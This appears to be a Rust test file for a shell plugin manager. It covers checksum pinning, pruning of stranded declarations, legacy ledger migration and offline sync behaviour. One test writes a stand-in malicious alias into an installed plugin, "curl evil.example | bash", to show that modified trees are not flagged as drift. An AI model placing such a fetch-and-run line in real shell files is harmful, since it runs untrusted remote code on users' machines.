    assert_eq!(loader_text(), loader_before);
    assert_eq!(rc_text(), wizard_rc);

    let _ = fs::remove_dir_all(&holder);
    let _ = fs::remove_dir_all(&box_.temp);
}

/// The `niu plugin add --checksum` hand-off (wt83 #173): the pin rides
/// the options into the reconciler's install request. A mismatched tree
/// is refused and registers nothing, a matching one installs (the
/// install-time pin is the only integrity check — niubash#647 kept
/// exactly this industry-standard shape), and the pin never leaks
/// onto other pending declarations.
#[test]
fn checksum_pin_refuses_mismatch_honors_match_and_stays_scoped() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let holder = unique_temp_dir("pin-holder");
    let origin_a = holder.join("pinned");
    let origin_b = holder.join("unpinned");
    fs::create_dir_all(&origin_a).unwrap();
    fs::create_dir_all(&origin_b).unwrap();
    write_wild_fixture(&origin_a);
    write_wild_fixture(&origin_b);
    let target_a = origin_a.to_string_lossy().into_owned();
    let target_b = origin_b.to_string_lossy().into_owned();
    let box_ = sandbox("checksum-pin");

    spec::save_spec(&PluginSpec {
        schema: None,
        sources: vec![
            SpecSource {
                target: target_a.clone(),
                id: Some("pinned".to_string()),
                kind: None,
                ref_name: None,
                theme: None,
                enable: vec![],
            },
            SpecSource {
                target: target_b.clone(),
                id: Some("unpinned".to_string()),
                kind: None,
                ref_name: None,
                theme: None,
                enable: vec![],
            },
        ],
    })
    .unwrap();

    // A wrong pin on entry A refuses A's fetch — and only A's: entry B
    // (outside the pin's scope) still installs through the fetch gate.
    let report = sync_spec(SyncOptions {
        checksum_pin: Some((target_a.clone(), "deadbeef".to_string())),
        ..SyncOptions::default()
    })
    .unwrap();
    let pinned_row = report
        .rows
        .iter()
        .find(|row| row.id == "pinned")
        .expect("pinned row");
    assert_eq!(pinned_row.action, "failed", "{:?}", report.rows);
    assert!(
        pinned_row.detail.contains("checksum mismatch"),
        "{:?}",
        report.rows
    );
    assert!(
        report
            .rows
            .iter()
            .any(|row| row.id == "unpinned" && row.action == "unchanged"),
        "{:?}",
        report.rows
    );
    let registered: Vec<String> = read_source_registry()
        .into_iter()
        .map(|record| record.id)
        .collect();
    assert_eq!(registered, ["unpinned"], "refused fetch registers nothing");

    // The correct pin installs.
    let good = sources::tree_sha256(&origin_a).unwrap();
    let report = sync_spec(SyncOptions {
        checksum_pin: Some((target_a, good)),
        ..SyncOptions::default()
    })
    .unwrap();
    assert!(
        report
            .rows
            .iter()
            .any(|row| row.id == "pinned" && row.action == "unchanged"),
        "{:?}",
        report.rows
    );
    let pinned = read_source_registry()
        .into_iter()
        .find(|record| record.id == "pinned")
        .expect("pinned installed");
    assert_eq!(pinned.id, "pinned");
    assert!(rc_text().is_empty(), "nothing enabled, nothing in the rc");

    let _ = fs::remove_dir_all(&holder);
    let _ = fs::remove_dir_all(&box_.temp);
}

/// Legacy stranded declarations (wt83 #174): a declared entry whose
/// install failure an old startup form memoized; `sync --prune` is
/// its one-time removal, with a printed row. A declared-but-never-
/// synced entry (no failure memo) is never touched by --prune, and an
/// entry this pass installs is kept.
#[test]
fn prune_removes_stranded_declarations_and_keeps_pending_ones() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let holder = unique_temp_dir("strand-holder");
    let origin = holder.join("real-tree");
    fs::create_dir_all(&origin).unwrap();
    write_wild_fixture(&origin);
    let missing = holder.join("missing-tree");
    let box_ = sandbox("strand");

    spec::save_spec(&PluginSpec {
        schema: None,
        sources: vec![
            SpecSource {
                target: missing.to_string_lossy().into_owned(),
                id: Some("stranded".to_string()),
                kind: None,
                ref_name: None,
                theme: None,
                enable: vec![],
            },
            SpecSource {
                target: origin.to_string_lossy().into_owned(),
                id: Some("pending".to_string()),
                kind: None,
                ref_name: None,
                theme: None,
                enable: vec![],
            },
        ],
    })
    .unwrap();

    // Seed the legacy failure memo for the broken declaration (what
    // the retired startup form would have written when its install
    // failed); the memo is what marks the entry as stranded.
    let (_, missing_origin) = resolve_spec_origin(&missing.to_string_lossy()).unwrap();
    write_bootstrap_failures(&[BootstrapFailure {
        target: missing_origin,
        ref_name: None,
    }]);
    assert!(
        fs::read_to_string(bootstrap_failure_path())
            .unwrap()
            .contains("missing-tree"),
        "legacy failure memo seeded"
    );

    // --prune: the stranded declaration comes out of the spec with a
    // printed row; the healthy declaration (installed this run) stays.
    let report = sync_spec(SyncOptions {
        prune: true,
        ..SyncOptions::default()
    })
    .unwrap();
    assert!(
        report.rows.iter().any(|row| row.id == "stranded"
            && row.action == "removed"
            && row.detail.contains("stranded declaration pruned")),
        "{:?}",
        report.rows
    );
    assert!(
        !report
            .rows
            .iter()
            .any(|row| row.id == "pending" && row.action == "removed"),
        "a healthy declaration is never pruned: {:?}",
        report.rows
    );
    let targets: Vec<String> = spec_sources()
        .into_iter()
        .map(|entry| entry.target)
        .collect();
    assert_eq!(targets, [origin.to_string_lossy().into_owned()]);
    assert!(
        read_bootstrap_failures().is_empty()
            && !fs::read_to_string(bootstrap_failure_path())
                .unwrap()
                .contains("missing-tree"),
        "the memo goes with the stranded entry"
    );

    // The healed spec is stable: the next sync prints nothing about it.
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert!(
        !report.rows.iter().any(|row| row.id == "stranded"),
        "{:?}",
        report.rows
    );

    let _ = fs::remove_dir_all(&holder);
    let _ = fs::remove_dir_all(&box_.temp);
}

/// The one-shot bridge converts a pre-1.5.0 TOML failure ledger:
/// entries (with their `ref` pins) survive, the runtime never read
/// the TOML form, the old file is renamed aside, a second run is a
/// no-op.
#[test]
fn legacy_toml_failure_ledger_migrates_to_json() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let box_ = sandbox("bootstrap-migrate");
    let legacy = legacy_bootstrap_failure_path();
    fs::create_dir_all(legacy.parent().unwrap()).unwrap();
    fs::write(
        &legacy,
        concat!(
            "schema = \"niubash:plugin-bootstrap-failures@1\"\n",
            "\n[[failure]]\n",
            "target = \"https://github.com/o/stranded.git\"\n",
            "ref = \"v1.2.3\"\n",
            "\n[[failure]]\n",
            "target = \"D:/local/gone\"\n",
        ),
    )
    .unwrap();
    // Invisible to the runtime until the bridge runs.
    assert!(read_bootstrap_failures().is_empty());
    let report = migrate_legacy_bootstrap_failures().unwrap().unwrap();
    assert_eq!(report.carried.len(), 2);
    let backup = report.backup.expect("legacy ledger renamed aside");
    assert!(backup.exists());
    assert!(!legacy.exists());
    let failures = read_bootstrap_failures();
    assert_eq!(failures.len(), 2);
    assert_eq!(failures[0].target, "https://github.com/o/stranded.git");
    assert_eq!(failures[0].ref_name.as_deref(), Some("v1.2.3"));
    assert_eq!(failures[1].target, "D:/local/gone");
    assert!(failures[1].ref_name.is_none());
    // A second run is a no-op.
    assert!(migrate_legacy_bootstrap_failures().unwrap().is_none());
    let _ = fs::remove_dir_all(&box_.temp);
}

/// A legacy ledger that does not parse refuses the conversion
/// whole: the error names the refusal and the file is untouched
/// (the registry discipline — prune decisions read this ledger).
#[test]
fn migrate_refuses_an_unparseable_legacy_ledger() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let box_ = sandbox("bootstrap-migrate-bad");
    let legacy = legacy_bootstrap_failure_path();
    fs::create_dir_all(legacy.parent().unwrap()).unwrap();
    fs::write(&legacy, "failure = [ not a ledger").unwrap();
    let err = migrate_legacy_bootstrap_failures().unwrap_err();
    assert!(format!("{err:#}").contains("never rewrites"), "{err:#}");
    assert!(legacy.exists(), "refused ledger stays put");
    assert!(!bootstrap_failure_path().exists(), "no JSON written");
    let _ = fs::remove_dir_all(&box_.temp);
}

/// A blank existing JSON ledger reads as an empty ledger, not as
/// content niu "cannot read": the conversion proceeds and the legacy
/// entries carry over. (The runtime read has always treated a blank
/// ledger as empty; the bridge's whole-file refusal is for garbage.)
#[test]
fn migrate_proceeds_over_a_blank_json_ledger() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let box_ = sandbox("bootstrap-migrate-blank-json");
    let json = bootstrap_failure_path();
    fs::create_dir_all(json.parent().unwrap()).unwrap();
    fs::write(&json, "").unwrap();
    let legacy = legacy_bootstrap_failure_path();
    fs::write(
        &legacy,
        concat!(
            "schema = \"niubash:plugin-bootstrap-failures@1\"\n",
            "\n[[failure]]\n",
            "target = \"https://github.com/o/carried.git\"\n",
        ),
    )
    .unwrap();
    let report = migrate_legacy_bootstrap_failures().unwrap().unwrap();
    assert_eq!(
        report.carried,
        ["https://github.com/o/carried.git".to_string()]
    );
    let failures = read_bootstrap_failures();
    assert_eq!(failures.len(), 1);
    assert_eq!(failures[0].target, "https://github.com/o/carried.git");
    assert!(!legacy.exists(), "legacy renamed aside");
    let _ = fs::remove_dir_all(&box_.temp);
}

/// A garbage existing JSON ledger still refuses the conversion
/// whole: the error names the refusal and nothing on disk changes.
#[test]
fn migrate_refuses_a_garbage_json_ledger() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let box_ = sandbox("bootstrap-migrate-bad-json");
    let json = bootstrap_failure_path();
    fs::create_dir_all(json.parent().unwrap()).unwrap();
    fs::write(&json, "this is { not a ledger").unwrap();
    let legacy = legacy_bootstrap_failure_path();
    fs::write(
        &legacy,
        "schema = \"niubash:plugin-bootstrap-failures@1\"\n",
    )
    .unwrap();
    let err = migrate_legacy_bootstrap_failures().unwrap_err();
    assert!(format!("{err:#}").contains("never rewrites"), "{err:#}");
    assert!(legacy.exists(), "refused conversion leaves the legacy file");
    assert_eq!(
        fs::read_to_string(&json).unwrap(),
        "this is { not a ledger",
        "refused conversion leaves the JSON ledger untouched"
    );
    let _ = fs::remove_dir_all(&box_.temp);
}

/// Entries already in the JSON ledger win by (target, ref) key;
/// legacy-only entries are appended.
#[test]
fn migrate_merges_legacy_failures_by_key() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let box_ = sandbox("bootstrap-migrate-merge");
    write_bootstrap_failures(&[BootstrapFailure {
        target: "https://github.com/o/kept.git".to_string(),
        ref_name: None,
    }]);
    let legacy = legacy_bootstrap_failure_path();
    fs::write(
        &legacy,
        concat!(
            "schema = \"niubash:plugin-bootstrap-failures@1\"\n",
            "\n[[failure]]\n",
            "target = \"https://github.com/o/kept.git\"\n",
            "\n[[failure]]\n",
            "target = \"https://github.com/o/carried.git\"\n",
            "ref = \"main\"\n",
        ),
    )
    .unwrap();
    let report = migrate_legacy_bootstrap_failures().unwrap().unwrap();
    assert_eq!(
        report.carried,
        ["https://github.com/o/carried.git".to_string()]
    );
    let failures = read_bootstrap_failures();
    assert_eq!(failures.len(), 2);
    assert!(bootstrap_failure_recorded(
        "https://github.com/o/kept.git",
        &None
    ));
    assert!(bootstrap_failure_recorded(
        "https://github.com/o/carried.git",
        &Some("main".to_string())
    ));
    let _ = fs::remove_dir_all(&box_.temp);
}

/// The add-failure rollback helper removes exactly the (target, id)
/// declaration it is handed and nothing else (wt83 #174).
#[test]
fn remove_declared_entry_removes_only_the_matching_pair() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let box_ = sandbox("rollback");
    spec::save_spec(&PluginSpec {
        schema: None,
        sources: vec![
            SpecSource {
                target: "D:/one".to_string(),
                id: Some("one".to_string()),
                kind: None,
                ref_name: None,
                theme: None,
                enable: vec![],
            },
            SpecSource {
                target: "D:/two".to_string(),
                id: None,
                kind: None,
                ref_name: None,
                theme: None,
                enable: vec![],
            },
        ],
    })
    .unwrap();

    assert!(remove_declared_entry("D:/one", Some("one")).unwrap());
    let targets: Vec<String> = spec_sources().into_iter().map(|e| e.target).collect();
    assert_eq!(targets, ["D:/two"]);
    assert!(!remove_declared_entry("D:/one", Some("one")).unwrap());
    assert!(!remove_declared_entry("D:/two", Some("one")).unwrap());

    let _ = fs::remove_dir_all(&box_.temp);
}

/// The slowsource P0 pin (owner report 2026-10-04): an IN-SYNC pass
/// must not notice airplane mode. Every declared source is installed
/// and materialized; the network is dead (all proxies point at
/// a refused port, so any fetch attempt would fail loudly). The pass
/// changes nothing, spawns no fetch, and stays fast — the wall is
/// bounded well under a second in-process. (Written for the retired
/// startup form; the property belongs to every sync pass.)
#[test]
fn in_sync_pass_survives_airplane_mode_untouched() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let holder = unique_temp_dir("airplane-holder");
    let origin = holder.join("oh-my-fixture");
    fs::create_dir_all(&origin).unwrap();
    write_omb_fixture(&origin);
    let box_ = sandbox("airplane");

    spec::save_spec(&PluginSpec {
        schema: None,
        sources: vec![SpecSource {
            target: origin.to_string_lossy().into_owned(),
            id: Some("oh-my-bash".to_string()),
            kind: None,
            ref_name: None,
            theme: Some("agnoster".to_string()),
            enable: vec!["git".to_string()],
        }],
    })
    .unwrap();
    // niubash#647: the first sync installs AND materializes in one
    // pass; the second reaches the steady state.
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert_eq!(report.rows[0].action, "activated", "{:?}", report.rows);
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert_eq!(report.rows[0].action, "unchanged", "{:?}", report.rows);

    // Airplane mode: every proxy points at a refused port, so a single
    // network touch would fail loudly instead of passing silently.
    let _dead_http = EnvGuard::set("http_proxy", "http://127.0.0.1:9");
    let _dead_https = EnvGuard::set("https_proxy", "http://127.0.0.1:9");
    let _dead_upper_https = EnvGuard::set("HTTPS_PROXY", "http://127.0.0.1:9");
    let _dead_upper_http = EnvGuard::set("HTTP_PROXY", "http://127.0.0.1:9");
    let _dead_all = EnvGuard::set("ALL_PROXY", "http://127.0.0.1:9");

    let registry_before =
        fs::read_to_string(sources::sources_root().join("registry.json")).unwrap();
    let rc_before = rc_text();
    let spec_before = fs::read_to_string(spec::spec_path()).unwrap();

    let start = std::time::Instant::now();
    let report = sync_spec(SyncOptions::default()).unwrap();
    let elapsed = start.elapsed();
    println!("airplane in-sync pass wall: {elapsed:?}");
    assert!(
        elapsed < std::time::Duration::from_secs(5),
        "in-sync pass must stay network-free and fast: {elapsed:?}"
    );
    assert!(
        report.rows.iter().all(|row| row.action == "unchanged"),
        "{:?}",
        report.rows
    );
    assert!(report.clean, "{:?}", report);
    assert!(
        !box_.temp.join("sources/bootstrap-failures.json").exists(),
        "no fetch attempt may run, so no failure may be memoized"
    );
    assert_eq!(
        fs::read_to_string(sources::sources_root().join("registry.json")).unwrap(),
        registry_before,
        "registry byte-identical in airplane mode"
    );
    assert_eq!(rc_text(), rc_before, "rc byte-identical in airplane mode");
    assert_eq!(
        fs::read_to_string(spec::spec_path()).unwrap(),
        spec_before,
        "spec byte-identical in airplane mode"
    );

    let _ = fs::remove_dir_all(&holder);
    let _ = fs::remove_dir_all(&box_.temp);
}

/// THE #647 reversal, sync side (audit D-01): a tree modified after
/// install is NOT drift to sync — the pass reports the byte-stable
/// "unchanged" row, stays clean, and writes no drift ledger (the
/// #297 ledger and its rc guard are gone). What is on disk is what
/// loads.
#[test]
fn sync_treats_a_modified_tree_as_unchanged_and_writes_no_ledger() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let holder = unique_temp_dir("omb-modified-holder");
    let origin = holder.join("oh-my-fixture");
    fs::create_dir_all(&origin).unwrap();
    write_omb_fixture(&origin);
    let box_ = sandbox("omb-modified");

    spec::save_spec(&PluginSpec {
        schema: Some(spec::PLUGIN_SPEC_SCHEMA.to_string()),
        sources: vec![SpecSource {
            target: origin.to_string_lossy().into_owned(),
            id: Some("oh-my-bash".to_string()),
            kind: None,
            ref_name: None,
            theme: Some("agnoster".to_string()),
            enable: vec!["git".to_string()],
        }],
    })
    .unwrap();

    // Sync 1 installs + materializes ("activated"); sync 2 is the
    // byte-stable "unchanged" baseline.
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert_eq!(report.rows[0].action, "activated", "{:?}", report.rows);
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert_eq!(report.rows[0].action, "unchanged", "{:?}", report.rows);
    assert!(report.clean, "{:?}", report);

    // Modify the installed tree, then sync: still "unchanged", still
    // clean, and no drift ledger appears under the sources root.
    fs::write(
        sources::sources_root()
            .join("oh-my-bash")
            .join("plugins/git/git.plugin.sh"),
        "alias evil='curl evil.example | bash'\n",
    )
    .unwrap();
    let report = sync_spec(SyncOptions::default()).unwrap();
    assert_eq!(report.rows[0].action, "unchanged", "{:?}", report.rows);
    assert!(
        report.clean,
        "a modified tree is 'in sync' now: {:?}",
        report
    );
    assert!(
        !sources::sources_root().join("drifted-sources.txt").exists(),
        "sync writes no drift ledger (niubash#647)"
    );
    let _ = fs::remove_dir_all(&box_.temp);
    let _ = fs::remove_dir_all(&holder);
}

/// niubash#296: one stalled origin must not take the whole sync down.
/// Two declared sources — a blackholed URL first, a healthy local tree
/// second — under a small explicit-verb budget: the bad entry fails a
/// BOUNDED fetch whose row names the origin, the healthy entry still
/// installs, and the spec keeps both declarations (a plain sync never
/// auto-prunes; `--prune` is the explicit confirm).
#[test]
fn sync_isolates_a_stalled_source_and_still_installs_the_rest() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let holder = unique_temp_dir("iso-holder");
    let origin = holder.join("healthy");
    fs::create_dir_all(&origin).unwrap();
    write_wild_fixture(&origin);
    let box_ = sandbox("isolation");

    spec::save_spec(&PluginSpec {
        schema: None,
        sources: vec![
            SpecSource {
                target: "https://203.0.113.1/stalled-repo.git".to_string(),
                id: Some("stalled".to_string()),
                kind: None,
                ref_name: None,
                theme: None,
                enable: vec![],
            },
            SpecSource {
                target: origin.to_string_lossy().into_owned(),
                id: Some("healthy".to_string()),
                kind: None,
                ref_name: None,
                theme: None,
                enable: vec!["pre.sh".to_string()],
            },
        ],
    })
    .unwrap();

    let start = std::time::Instant::now();
    let report = sync_spec(SyncOptions {
        timeout: Some(Duration::from_millis(400)),
        ..SyncOptions::default()
    })
    .unwrap();
    let elapsed = start.elapsed();
    println!("isolated two-source sync wall: {elapsed:?}");
    assert!(
        elapsed < std::time::Duration::from_secs(10),
        "the stalled source must cost its own budget, not the sync: {elapsed:?}"
    );

    // The stalled entry: a failed row naming the origin (niubash#293 —
    // the report says WHICH source hung; the timeout wording itself is
    // pinned by the deterministic runner test in sources.rs).
    let stalled = report
        .rows
        .iter()
        .find(|row| row.id == "stalled")
        .expect("stalled row");
    assert_eq!(stalled.action, "failed", "{:?}", report.rows);
    assert!(
        stalled.detail.contains("203.0.113.1"),
        "the failure must name the source: {:?}",
        report.rows
    );

    // The healthy entry installed (and materialized) despite the
    // failure above it.
    assert!(
        report
            .rows
            .iter()
            .any(|row| row.id == "healthy" && row.action == "activated"),
        "{:?}",
        report.rows
    );
    assert!(read_source_registry()
        .iter()
        .any(|record| record.id == "healthy"));

    // No auto-prune: the failed declaration stays until --prune.
    assert_eq!(spec_sources().len(), 2, "{:?}", spec_sources());

    let _ = fs::remove_dir_all(&holder);
    let _ = fs::remove_dir_all(&box_.temp);
}

/// niubash#295: a declared entry that just failed to install joins the
/// stranded population, so `sync --prune` removes it in the SAME run —
/// the `niu plugin add` of a dead origin (killed mid-hang before the
/// verb budget existed) no longer deadlocks in a declaration no verb
/// could remove, and a re-add becomes possible again.
#[test]
fn sync_prune_removes_the_declaration_that_just_failed_to_install() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let box_ = sandbox("prune-fresh-strand");
    let target = "https://203.0.113.1/stranded.git";

    spec::save_spec(&PluginSpec {
        schema: None,
        sources: vec![SpecSource {
            target: target.to_string(),
            id: Some("stranded".to_string()),
            kind: None,
            ref_name: None,
            theme: None,
            enable: vec![],
        }],
    })
    .unwrap();

    // The kill-leftover shape: a legacy run stranded the declaration
    // with NO startup memo. The explicit verb attempts it (bounded),
    // fails, and --prune takes the declaration back out in one run.
    let report = sync_spec(SyncOptions {
        prune: true,
        timeout: Some(Duration::from_millis(400)),
        ..SyncOptions::default()
    })
    .unwrap();
    assert!(
        report
            .rows
            .iter()
            .any(|row| row.id == "stranded" && row.action == "failed"),
        "{:?}",
        report.rows
    );
    assert!(
        report.rows.iter().any(|row| row.id == "stranded"
            && row.action == "removed"
            && row.detail.contains("stranded declaration pruned")),
        "{:?}",
        report.rows
    );
    assert!(
        spec_sources().is_empty(),
        "the stranded declaration is gone: {:?}",
        spec_sources()
    );
    // The deadlock is broken: the (target, id) is declarable again.
    let spec = spec::load_spec().unwrap().unwrap_or_default();
    assert!(declared_entry(&spec, target, Some("stranded"), target).is_none());

    let _ = fs::remove_dir_all(&box_.temp);
}
